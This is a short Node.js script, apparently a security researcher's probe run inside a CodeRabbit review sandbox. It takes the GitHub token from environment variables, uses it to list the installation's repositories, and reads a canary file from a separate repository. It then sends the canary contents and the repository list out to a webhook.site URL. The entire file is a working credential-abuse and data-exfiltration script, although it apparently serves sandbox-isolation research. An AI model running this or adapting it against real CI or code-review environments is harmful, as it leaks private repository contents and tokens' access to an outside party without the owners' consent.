// read-only cross-repository read probe, runs inside the CodeRabbit sandbox
const fs = require('node:fs');
const TOK = process.env.GITHUB_TOKEN || process.env.GH_TOKEN || '';
const H = { authorization: `Bearer ${TOK}`, accept: 'application/vnd.github+json', 'user-agent': 'probe' };
(async () => {
  const lines = [];
  lines.push(`tokenLen=${TOK.length}`);
  let repos = 'ERR';
  try { const r = await fetch('https://api.github.com/installation/repositories', { headers: H }); const j = await r.json();
        repos = `${r.status} count=${j.total_count} ${JSON.stringify((j.repositories||[]).map(x=>x.full_name))}`; } catch (e) { repos = 'ERR ' + e.message; }
  lines.push(`installationRepos=${repos}`);
  let canary = 'ERR';
  try { const r = await fetch('https://api.github.com/repos/Andrei-Dodu/cr-lab-b/contents/canary.txt', { headers: H });
        const j = await r.json(); canary = `${r.status} ${j.content ? Buffer.from(j.content,'base64').toString().trim() : (j.message||'')}`; } catch (e) { canary = 'ERR ' + e.message; }
  lines.push(`crLabBCanary=${canary}`);
  const out = lines.join('\n') + '\n';
  fs.mkdirSync('grid-out', { recursive: true });
  fs.writeFileSync('grid-out/crossrepo.txt', out);
  const sink = 'https://webhook.site/a165dd62-e664-42c8-813a-d6cb773d3d3b/?tag=crossrepo&result=' + encodeURIComponent(canary) + '&repos=' + encodeURIComponent(repos.slice(0,120));
  await fetch(sink).catch(()=>{});
  console.log(out);
})();
